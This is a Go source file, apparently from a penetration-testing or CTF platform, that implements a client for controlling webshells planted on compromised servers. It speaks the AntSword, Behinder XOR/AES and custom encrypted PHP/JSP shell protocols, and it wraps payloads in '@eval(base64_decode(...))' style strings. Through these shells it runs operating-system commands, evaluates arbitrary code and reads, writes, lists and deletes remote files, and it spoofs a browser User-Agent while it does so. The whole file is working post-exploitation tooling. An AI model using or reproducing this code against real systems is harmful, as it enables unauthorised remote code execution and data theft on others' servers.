package webshell

import (
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/md5"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

const (
	jsonMarker = "CTFP_JSON:"
	errMarker  = "CTFP_ERR:"
	intMarker  = "CTFP_INT:"
	okMarker   = "CTFP_OK"
	maxRespLen = 16 << 20
)

// DefaultHTTPClient returns an HTTP client suitable for webshell traffic
// (self-signed HTTPS is common on targets, proxy env vars are honored).
func DefaultHTTPClient() *http.Client {
	return &http.Client{
		Timeout: DefaultTimeout,
		Transport: &http.Transport{
			Proxy:           http.ProxyFromEnvironment,
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, //nolint:gosec // pentest targets often use self-signed certs
		},
	}
}

func md5Sum(b []byte) []byte {
	s := md5.Sum(b)
	return s[:]
}

func sha256Sum(b []byte) []byte {
	s := sha256.Sum256(b)
	return s[:]
}

func randomHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func rot13Bytes(in []byte) []byte {
	out := make([]byte, len(in))
	for i, c := range in {
		switch {
		case c >= 'a' && c <= 'z':
			out[i] = 'a' + (c-'a'+13)%26
		case c >= 'A' && c <= 'Z':
			out[i] = 'A' + (c-'A'+13)%26
		default:
			out[i] = c
		}
	}
	return out
}

func rot13String(s string) string { return string(rot13Bytes([]byte(s))) }

type httpStatusError struct {
	Status int
	Body   string
}

func (e *httpStatusError) Error() string {
	snip := snippet(e.Body, 180)
	if snip != "" {
		return fmt.Sprintf("HTTP %d: %s", e.Status, snip)
	}
	return fmt.Sprintf("HTTP %d", e.Status)
}

type shellTransport struct {
	rawURL  string
	hc      *http.Client
	headers map[string]string
}

func newTransport(rawURL string, hc *http.Client, headers map[string]string) (*shellTransport, error) {
	rawURL = strings.TrimSpace(rawURL)
	u, err := url.Parse(rawURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return nil, errors.New("无效的 Webshell URL（需要 http:// 或 https:// 地址）")
	}
	if hc == nil {
		hc = DefaultHTTPClient()
	}
	return &shellTransport{rawURL: rawURL, hc: hc, headers: headers}, nil
}

func (t *shellTransport) do(ctx context.Context, method string, body []byte, contentType string) (string, error) {
	if _, ok := ctx.Deadline(); !ok {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, DefaultTimeout)
		defer cancel()
	}
	req, err := http.NewRequestWithContext(ctx, method, t.rawURL, bytes.NewReader(body))
	if err != nil {
		return "", err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36")
	for k, v := range t.headers {
		if k != "" {
			req.Header.Set(k, v)
		}
	}
	resp, err := t.hc.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, maxRespLen))
	if err != nil {
		return "", err
	}
	text := string(data)
	if resp.StatusCode >= 400 {
		return text, &httpStatusError{Status: resp.StatusCode, Body: text}
	}
	return text, nil
}

func (t *shellTransport) postForm(ctx context.Context, values url.Values) (string, error) {
	return t.do(ctx, http.MethodPost, formEncode(values), "application/x-www-form-urlencoded")
}

func (t *shellTransport) postRaw(ctx context.Context, body []byte) (string, error) {
	return t.do(ctx, http.MethodPost, body, "application/x-www-form-urlencoded")
}

// phpSender abstracts an AntSword/Behinder/encrypted PHP execution channel.
type phpSender interface {
	sendPHP(ctx context.Context, code string) (string, error)
}

// phpEvalClient speaks the AntSword PHP eval protocol with raw/base64/rot13
// request encoders.
type phpEvalClient struct {
	t     *shellTransport
	param string
	enc   string // raw | base64 | rot13
}

func (c *phpEvalClient) sendPHP(ctx context.Context, code string) (string, error) {
	v := url.Values{}
	var randName string
	switch c.enc {
	case "base64":
		randName = randomParam()
		v.Set(c.param, "@eval(@base64_decode($_POST['"+randName+"']));")
		v.Set(randName, base64.StdEncoding.EncodeToString([]byte(code)))
	case "rot13":
		randName = randomParam()
		v.Set(c.param, "@eval(@str_rot13($_POST['"+randName+"']));")
		v.Set(randName, rot13String(code))
	default:
		v.Set(c.param, code)
	}
	return c.t.postForm(ctx, v)
}

// phpCmdClient handles simple command-mode webshells (a POST command parameter
// executed by the target OS shell, e.g. <?php system($_POST['cmd']);?> or a
// JSP Runtime.exec command shell). File operations are implemented on top of
// that command channel using POSIX shell or PowerShell primitives.
type phpCmdClient struct {
	t        *shellTransport
	param    string
	platform string // optional hint: linux/darwin/unix or windows
	// run overrides the HTTP command transport in tests.
	run func(ctx context.Context, command string) (string, error)
	// chunkOverride lowers the POSIX chunk size in tests (0 = default constant).
	chunkOverride int
}

func (c *phpCmdClient) exec(ctx context.Context, command string) (string, error) {
	if c.run != nil {
		return c.run(ctx, command)
	}
	v := url.Values{}
	v.Set(c.param, command)
	return c.t.postForm(ctx, v)
}

func (c *phpCmdClient) Exec(ctx context.Context, cmd string) (string, error) {
	return c.exec(ctx, cmd)
}

func unsupported(method string) error {
	return fmt.Errorf("%w（%s）", ErrUnsupported, method)
}

func (c *phpCmdClient) Eval(context.Context, string) (string, error) { return "", unsupported("eval") }

// behinderXORClient implements Behinder's non-openssl XOR fallback transport:
// body = base64(XOR("junk|" + phpCode, key[(i+1)&15])).
type behinderXORClient struct {
	t   *shellTransport
	key []byte
}

func (c *behinderXORClient) sendPHP(ctx context.Context, code string) (string, error) {
	// Evaluate the user code through base64 inside the eval argument so that
	// arbitrary PHP (including '|') cannot collide with Behinder's separator.
	wrapped := "@eval(base64_decode('" + base64.StdEncoding.EncodeToString([]byte(code)) + "'));"
	payload := []byte("junk|" + wrapped)
	for i := range payload {
		payload[i] ^= c.key[(i+1)&15]
	}
	body := base64.StdEncoding.EncodeToString(payload)
	return c.t.postRaw(ctx, []byte(body))
}

// behinderAESClient implements Behinder v3/v4 PHP AES transport. The stock
// shell.php calls openssl_decrypt($post, "AES128", $key) with no explicit IV,
// which resolves to AES-128-CBC with an all-zero IV and PKCS#7 padding; the
// request body is base64(ciphertext) of "junk|" + php code.
type behinderAESClient struct {
	t   *shellTransport
	key []byte
}

func (c *behinderAESClient) sendPHP(ctx context.Context, code string) (string, error) {
	wrapped := "@eval(base64_decode('" + base64.StdEncoding.EncodeToString([]byte(code)) + "'));"
	plain := []byte("junk|" + wrapped)
	block, err := aes.NewCipher(c.key)
	if err != nil {
		return "", err
	}
	pad := aes.BlockSize - len(plain)%aes.BlockSize
	padded := append(append([]byte{}, plain...), bytes.Repeat([]byte{byte(pad)}, pad)...)
	out := make([]byte, len(padded))
	iv := make([]byte, aes.BlockSize) // PHP/OpenSSL default empty IV = zero-filled block
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(out, padded)
	body := base64.StdEncoding.EncodeToString(out)
	return c.t.postRaw(ctx, []byte(body))
}

// aspxClient speaks the AntSword ASPX JScript eval protocol.
type aspxClient struct {
	t     *shellTransport
	param string
	enc   string // raw | base64
}

func (c *aspxClient) sendJScript(ctx context.Context, code string) (string, error) {
	v := url.Values{}
	switch c.enc {
	case "base64":
		randName := randomParam()
		v.Set(c.param, `eval(System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String(Request.Item["`+randName+`"])),"unsafe");`)
		v.Set(randName, base64.StdEncoding.EncodeToString([]byte(code)))
	default:
		v.Set(c.param, code)
	}
	return c.t.postForm(ctx, v)
}

func (c *aspxClient) Exec(ctx context.Context, cmd string) (string, error) {
	code := aspxExecCode(cmd)
	return c.sendJScript(ctx, code)
}

func (c *aspxClient) Eval(ctx context.Context, code string) (string, error) {
	return c.sendJScript(ctx, code)
}

func (c *aspxClient) Read(context.Context, string, int64, int64) ([]byte, bool, error) {
	return nil, false, unsupported("read")
}
func (c *aspxClient) Write(ctx context.Context, path string, data []byte, appendMode bool) (int, error) {
	return writeViaSnippet(ctx, path, data, appendMode, func(ctx context.Context, code string) (string, error) {
		return c.sendJScript(ctx, code)
	}, aspxWriteCode)
}
func (c *aspxClient) List(context.Context, string) ([]FileEntry, error) {
	return nil, unsupported("list")
}

// jspjsClient speaks the AntSword JSPJS (ScriptEngine JS eval) protocol.
type jspjsClient struct {
	t     *shellTransport
	param string
}

func (c *jspjsClient) sendJS(ctx context.Context, code string) (string, error) {
	v := url.Values{}
	v.Set(c.param, code)
	return c.t.postForm(ctx, v)
}

func (c *jspjsClient) Exec(ctx context.Context, cmd string) (string, error) {
	return c.sendJS(ctx, jspjsExecCode(cmd))
}

func (c *jspjsClient) Eval(ctx context.Context, code string) (string, error) {
	return c.sendJS(ctx, code)
}

func (c *jspjsClient) Read(context.Context, string, int64, int64) ([]byte, bool, error) {
	return nil, false, unsupported("read")
}
func (c *jspjsClient) Write(ctx context.Context, path string, data []byte, appendMode bool) (int, error) {
	return writeViaSnippet(ctx, path, data, appendMode, func(ctx context.Context, code string) (string, error) {
		return c.sendJS(ctx, code)
	}, jspjsWriteCode)
}
func (c *jspjsClient) List(context.Context, string) ([]FileEntry, error) {
	return nil, unsupported("list")
}

// writeViaSnippet writes data in chunks using a code-snippet builder. The
// builder must return code that prints CTFP_INT:<bytes written>.
func writeViaSnippet(ctx context.Context, path string, data []byte, appendMode bool, send func(ctx context.Context, code string) (string, error), build func(path string, chunk []byte, appendMode bool) string) (int, error) {
	const chunkSize = 256 * 1024
	if len(data) == 0 {
		out, err := send(ctx, build(path, nil, appendMode))
		if err != nil {
			return 0, err
		}
		n, ok := extractIntMarker(out)
		if !ok {
			return 0, fmt.Errorf("写入响应格式异常: %s", snippet(out, 160))
		}
		return n, nil
	}
	total := 0
	for off := 0; off < len(data); off += chunkSize {
		end := off + chunkSize
		if end > len(data) {
			end = len(data)
		}
		out, err := send(ctx, build(path, data[off:end], appendMode || off > 0))
		if err != nil {
			return total, err
		}
		n, ok := extractIntMarker(out)
		if !ok {
			return total, fmt.Errorf("写入响应格式异常: %s", snippet(out, 160))
		}
		total += n
	}
	return total, nil
}

// phpCodeClient implements Client/FileOps on top of any phpSender.
type phpCodeClient struct {
	sender phpSender
}

func (c *phpCodeClient) Eval(ctx context.Context, code string) (string, error) {
	out, err := c.sender.sendPHP(ctx, code)
	if err != nil {
		return out, err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return "", errors.New(msg)
	}
	return out, nil
}

func (c *phpCodeClient) Exec(ctx context.Context, cmd string) (string, error) {
	out, err := c.sender.sendPHP(ctx, phpExecCode(cmd))
	if err != nil {
		return out, err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return "", errors.New(msg)
	}
	return out, nil
}

func (c *phpCodeClient) Read(ctx context.Context, path string, offset, max int64) ([]byte, bool, error) {
	if offset < 0 {
		offset = 0
	}
	if max <= 0 || max > MaxFileChunk {
		max = MaxFileChunk
	}
	out, err := c.sender.sendPHP(ctx, phpReadCode(path, offset, max))
	if err != nil {
		return nil, false, err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return nil, false, errors.New(msg)
	}
	var res struct {
		Data      string `json:"data"`
		Truncated bool   `json:"truncated"`
	}
	if err := parsePHPJSON(out, &res); err != nil {
		return nil, false, err
	}
	data, err := base64Decode(res.Data)
	if err != nil {
		return nil, false, fmt.Errorf("解析文件内容失败: %w", err)
	}
	return data, res.Truncated, nil
}

func (c *phpCodeClient) Write(ctx context.Context, path string, data []byte, appendMode bool) (int, error) {
	// Chunk at MaxFileChunk and use append for subsequent chunks.
	total := 0
	if len(data) == 0 {
		out, err := c.sender.sendPHP(ctx, phpWriteCode(path, nil, appendMode))
		if err != nil {
			return 0, err
		}
		if msg, ok := extractMarker(out, errMarker); ok {
			return 0, errors.New(msg)
		}
		return 0, nil
	}
	for off := 0; off < len(data); off += MaxFileChunk {
		end := off + MaxFileChunk
		if end > len(data) {
			end = len(data)
		}
		app := appendMode || off > 0
		out, err := c.sender.sendPHP(ctx, phpWriteCode(path, data[off:end], app))
		if err != nil {
			return total, err
		}
		if msg, ok := extractMarker(out, errMarker); ok {
			return total, errors.New(msg)
		}
		n, ok := extractIntMarker(out)
		if !ok {
			return total, fmt.Errorf("写入响应格式异常: %s", snippet(out, 160))
		}
		total += n
	}
	return total, nil
}

func (c *phpCodeClient) List(ctx context.Context, dir string) ([]FileEntry, error) {
	out, err := c.sender.sendPHP(ctx, phpListCode(dir))
	if err != nil {
		return nil, err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return nil, errors.New(msg)
	}
	var entries []FileEntry
	if err := parsePHPJSON(out, &entries); err != nil {
		return nil, err
	}
	if entries == nil {
		entries = []FileEntry{}
	}
	return entries, nil
}

func (c *phpCodeClient) Mkdir(ctx context.Context, path string) error {
	out, err := c.sender.sendPHP(ctx, phpMkdirCode(path))
	if err != nil {
		return err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return errors.New(msg)
	}
	if !strings.Contains(out, okMarker) {
		return fmt.Errorf("创建目录响应异常: %s", snippet(out, 160))
	}
	return nil
}

func (c *phpCodeClient) Rename(ctx context.Context, src, dst string) error {
	out, err := c.sender.sendPHP(ctx, phpRenameCode(src, dst))
	if err != nil {
		return err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return errors.New(msg)
	}
	if !strings.Contains(out, okMarker) {
		return fmt.Errorf("重命名响应异常: %s", snippet(out, 160))
	}
	return nil
}

func (c *phpCodeClient) Delete(ctx context.Context, path string) error {
	out, err := c.sender.sendPHP(ctx, phpDeleteCode(path))
	if err != nil {
		return err
	}
	if msg, ok := extractMarker(out, errMarker); ok {
		return errors.New(msg)
	}
	if !strings.Contains(out, okMarker) {
		return fmt.Errorf("删除响应异常: %s", snippet(out, 160))
	}
	return nil
}

// encryptedPHPClient implements the platform-generated phpenc shell.
// The shell uses AES-256-GCM when available and falls back to AES-256-CBC +
// HMAC-SHA256 on older PHP builds; the client auto-detects and remembers which.
type encryptedPHPClient struct {
	t    *shellTransport
	key  []byte
	mu   sync.Mutex
	mode int // 0 auto, 1 gcm, 2 cbc
}

func (c *encryptedPHPClient) sendPHP(ctx context.Context, code string) (string, error) {
	return c.sendEncrypted(ctx, code)
}

func (c *encryptedPHPClient) cachedMode() int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.mode
}

func (c *encryptedPHPClient) rememberMode(mode int) {
	c.mu.Lock()
	c.mode = mode
	c.mu.Unlock()
}

func (c *encryptedPHPClient) sendEncrypted(ctx context.Context, code string) (string, error) {
	modes := []int{1, 2}
	if m := c.cachedMode(); m != 0 {
		modes = []int{m}
	}
	var lastErr error
	for _, mode := range modes {
		out, err := c.sendWithMode(ctx, code, mode)
		if err == nil {
			c.rememberMode(mode)
			return out, nil
		}
		lastErr = err
	}
	if lastErr == nil {
		lastErr = errors.New("加密请求失败")
	}
	return "", lastErr
}

func (c *encryptedPHPClient) sendWithMode(ctx context.Context, code string, mode int) (string, error) {
	var packet []byte
	var err error
	if mode == 1 {
		packet, err = encryptGCM(c.key, []byte(code))
	} else {
		packet, err = encryptCBCPacket(c.key, []byte(code))
	}
	if err != nil {
		return "", err
	}
	body := base64.StdEncoding.EncodeToString(packet)
	resp, err := c.t.postRaw(ctx, []byte(body))
	if err != nil {
		return resp, err
	}
	raw, derr := base64Decode(strings.TrimSpace(resp))
	if derr != nil || len(raw) == 0 {
		return "", errors.New("解密响应失败: 响应为空或不是有效 Base64")
	}
	// Prefer the mode we sent, then try the other as defense in depth.
	if mode == 1 {
		if out, e := decryptGCM(c.key, raw); e == nil {
			return string(out), nil
		}
		if out, e := decryptCBCPacket(c.key, raw); e == nil {
			return string(out), nil
		}
	} else {
		if out, e := decryptCBCPacket(c.key, raw); e == nil {
			return string(out), nil
		}
		if out, e := decryptGCM(c.key, raw); e == nil {
			return string(out), nil
		}
	}
	return "", errors.New("解密响应失败: 密钥不匹配或密文损坏")
}

// encryptCBCPacket produces iv(16) || hmac-sha256(32) || aes-256-cbc-ct.
func encryptCBCPacket(key, plain []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	pad := aes.BlockSize - len(plain)%aes.BlockSize
	padded := append(append([]byte{}, plain...), bytesRepeat(byte(pad), pad)...)
	iv := make([]byte, aes.BlockSize)
	if _, err := rand.Read(iv); err != nil {
		return nil, err
	}
	ct := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, padded)
	mac := hmac.New(sha256.New, key)
	mac.Write(iv)
	mac.Write(ct)
	sum := mac.Sum(nil)
	out := make([]byte, 0, len(iv)+len(sum)+len(ct))
	out = append(out, iv...)
	out = append(out, sum...)
	out = append(out, ct...)
	return out, nil
}

// decryptCBCPacket reverses encryptCBCPacket.
func decryptCBCPacket(key, raw []byte) ([]byte, error) {
	if len(raw) < aes.BlockSize+sha256.Size+aes.BlockSize {
		return nil, errors.New("CBC 密文长度不足")
	}
	iv := raw[:aes.BlockSize]
	sum := raw[aes.BlockSize : aes.BlockSize+sha256.Size]
	ct := raw[aes.BlockSize+sha256.Size:]
	if len(ct)%aes.BlockSize != 0 {
		return nil, errors.New("CBC 密文块长度错误")
	}
	mac := hmac.New(sha256.New, key)
	mac.Write(iv)
	mac.Write(ct)
	if !hmac.Equal(sum, mac.Sum(nil)) {
		return nil, errors.New("HMAC 校验失败")
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(ct))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(out, ct)
	pad := int(out[len(out)-1])
	if pad <= 0 || pad > aes.BlockSize || pad > len(out) {
		return nil, errors.New("padding 无效")
	}
	for _, b := range out[len(out)-pad:] {
		if int(b) != pad {
			return nil, errors.New("padding 无效")
		}
	}
	return out[:len(out)-pad], nil
}

func bytesRepeat(b byte, n int) []byte {
	out := make([]byte, n)
	for i := range out {
		out[i] = b
	}
	return out
}

// encryptedJSPClient implements the platform-generated jspenc shell (JS payload).
type encryptedJSPClient struct {
	t   *shellTransport
	key []byte
}

func (c *encryptedJSPClient) sendJS(ctx context.Context, code string) (string, error) {
	packet, err := encryptGCM(c.key, []byte(code))
	if err != nil {
		return "", err
	}
	body := base64.StdEncoding.EncodeToString(packet)
	resp, err := c.t.postRaw(ctx, []byte(body))
	if err != nil {
		return resp, err
	}
	raw, err := base64Decode(strings.TrimSpace(resp))
	if err != nil {
		return "", fmt.Errorf("解密响应失败: %w", err)
	}
	out, err := decryptGCM(c.key, raw)
	if err != nil {
		return "", fmt.Errorf("解密响应失败: %w", err)
	}
	return string(out), nil
}

func (c *encryptedJSPClient) Exec(ctx context.Context, cmd string) (string, error) {
	return c.sendJS(ctx, jspEncExecCode(cmd))
}

func (c *encryptedJSPClient) Eval(ctx context.Context, code string) (string, error) {
	return c.sendJS(ctx, code)
}

func (c *encryptedJSPClient) Read(context.Context, string, int64, int64) ([]byte, bool, error) {
	return nil, false, unsupported("read")
}
func (c *encryptedJSPClient) Write(ctx context.Context, path string, data []byte, appendMode bool) (int, error) {
	return writeViaSnippet(ctx, path, data, appendMode, func(ctx context.Context, code string) (string, error) {
		return c.sendJS(ctx, code)
	}, jspEncWriteCode)
}
func (c *encryptedJSPClient) List(context.Context, string) ([]FileEntry, error) {
	return nil, unsupported("list")
}

func encryptGCM(key, plain []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, err
	}
	return append(nonce, gcm.Seal(nil, nonce, plain, nil)...), nil
}

func decryptGCM(key, packet []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	if len(packet) < gcm.NonceSize()+gcm.Overhead() {
		return nil, errors.New("密文长度不足")
	}
	nonce := packet[:gcm.NonceSize()]
	ct := packet[gcm.NonceSize():]
	return gcm.Open(nil, nonce, ct, nil)
}

// parseKey decodes a base64 32-byte platform shell key.
func parseKey(secret string) ([]byte, error) {
	raw, err := base64Decode(strings.TrimSpace(secret))
	if err != nil || len(raw) != 32 {
		return nil, errors.New("密钥必须是 Base64 编码的 32 字节值")
	}
	return raw, nil
}

// AuthFromSecret resolves an effective AuthConfig.
func normalizeAuth(kind string, cfg AuthConfig, secret string) AuthConfig {
	secret = normalizeSecret(kind, secret)
	if cfg.Param == "" {
		cfg.Param = secret
	}
	if cfg.Param == "" {
		cfg.Param = defaultParamName
	}
	cfg.Encoder = strings.ToLower(strings.TrimSpace(cfg.Encoder))
	if cfg.Encoder == "" {
		cfg.Encoder = "auto"
	}
	return cfg
}

// NewClient creates a Client using the plan's compatibility signature.
// auth may contain "param", "encoder" and "header:<Name>" keys.
// secret is the connection password / parameter name / key.
func NewClient(shellType, rawURL string, auth map[string]string, secret []byte) (Client, error) {
	cfg := AuthConfig{}
	for k, v := range auth {
		switch strings.ToLower(k) {
		case "param", "pwd", "password":
			cfg.Param = v
		case "encoder", "encode":
			cfg.Encoder = v
		}
	}
	return NewClientConfig(shellType, rawURL, cfg, string(secret), nil)
}

// NewClientConfig creates a Client with full auth configuration and optional
// HTTP client. For auto shell types, pass the resolved kind (or use Probe first).
func NewClientConfig(shellType, rawURL string, cfg AuthConfig, secret string, hc *http.Client) (Client, error) {
	kind := NormalizeType(shellType)
	if kind == KindAuto || kind == "" {
		kind = KindPHP
	}
	if kind == KindSuo5 {
		return nil, ErrSuo5ProxyOnly
	}
	effective := normalizeAuth(kind, cfg, secret)
	t, err := newTransport(rawURL, hc, cfg.Headers)
	if err != nil {
		return nil, err
	}
	effectiveSecret := normalizeSecret(kind, secret)
	switch kind {
	case KindPHP:
		enc := effective.Encoder
		if enc == "auto" || enc == "" {
			enc = "raw"
		}
		return &phpCodeClient{sender: &phpEvalClient{t: t, param: effective.Param, enc: enc}}, nil
	case KindPHPCmd:
		return &phpCmdClient{t: t, param: effective.Param, platform: effective.Platform}, nil
	case KindPHPXor:
		return &phpCodeClient{sender: &behinderXORClient{t: t, key: BehinderKey(effectiveSecret)}}, nil
	case KindBehinderPHP:
		return &phpCodeClient{sender: &behinderAESClient{t: t, key: BehinderKey(effectiveSecret)}}, nil
	case KindASPX:
		enc := effective.Encoder
		if enc == "auto" || enc == "" {
			enc = "raw"
		}
		return &aspxClient{t: t, param: effective.Param, enc: enc}, nil
	case KindJSPJS:
		return &jspjsClient{t: t, param: effective.Param}, nil
	case KindPHPEnc:
		key, err := parseKey(effectiveSecret)
		if err != nil {
			return nil, err
		}
		return &phpCodeClient{sender: &encryptedPHPClient{t: t, key: key}}, nil
	case KindJSPEnc:
		key, err := parseKey(effectiveSecret)
		if err != nil {
			return nil, err
		}
		return &encryptedJSPClient{t: t, key: key}, nil
	default:
		return nil, fmt.Errorf("不支持的 Webshell 类型: %s", shellType)
	}
}

// parsePHPJSON extracts the JSON payload after jsonMarker.
func parsePHPJSON(resp string, out any) error {
	idx := strings.Index(resp, jsonMarker)
	if idx < 0 {
		return fmt.Errorf("响应中未找到数据标记: %s", snippet(resp, 180))
	}
	payload := resp[idx+len(jsonMarker):]
	// Trailing output (e.g. PHP notices) is tolerated by decoding the first JSON value.
	dec := json.NewDecoder(strings.NewReader(payload))
	if err := dec.Decode(out); err != nil {
		return fmt.Errorf("解析响应 JSON 失败: %w（%s）", err, snippet(payload, 160))
	}
	return nil
}

func extractMarker(resp, marker string) (string, bool) {
	idx := strings.Index(resp, marker)
	if idx < 0 {
		return "", false
	}
	msg := strings.TrimSpace(resp[idx+len(marker):])
	if len(msg) > 400 {
		msg = msg[:400]
	}
	return msg, true
}

func extractIntMarker(resp string) (int, bool) {
	idx := strings.Index(resp, intMarker)
	if idx < 0 {
		return 0, false
	}
	rest := strings.TrimSpace(resp[idx+len(intMarker):])
	var n int
	if _, err := fmt.Sscanf(rest, "%d", &n); err != nil {
		return 0, false
	}
	return n, true
}

func snippet(s string, max int) string {
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > max {
		return s[:max] + "…"
	}
	return s
}

// maskSecret helper for logs.
func MaskSecret(s string) string {
	if s == "" {
		return ""
	}
	if len(s) <= 2 {
		return strings.Repeat("*", len(s))
	}
	return s[:1] + strings.Repeat("*", len(s)-2) + s[len(s)-1:]
}

// truncateOutput limits command output to MaxCommandOutput (plan 64KB cap).
func TruncateOutput(s string) (string, bool) {
	if len(s) <= MaxCommandOutput {
		return s, false
	}
	return s[:MaxCommandOutput] + "\n...[输出已截断，共 " + fmt.Sprintf("%d", len(s)) + " 字节]", true
}
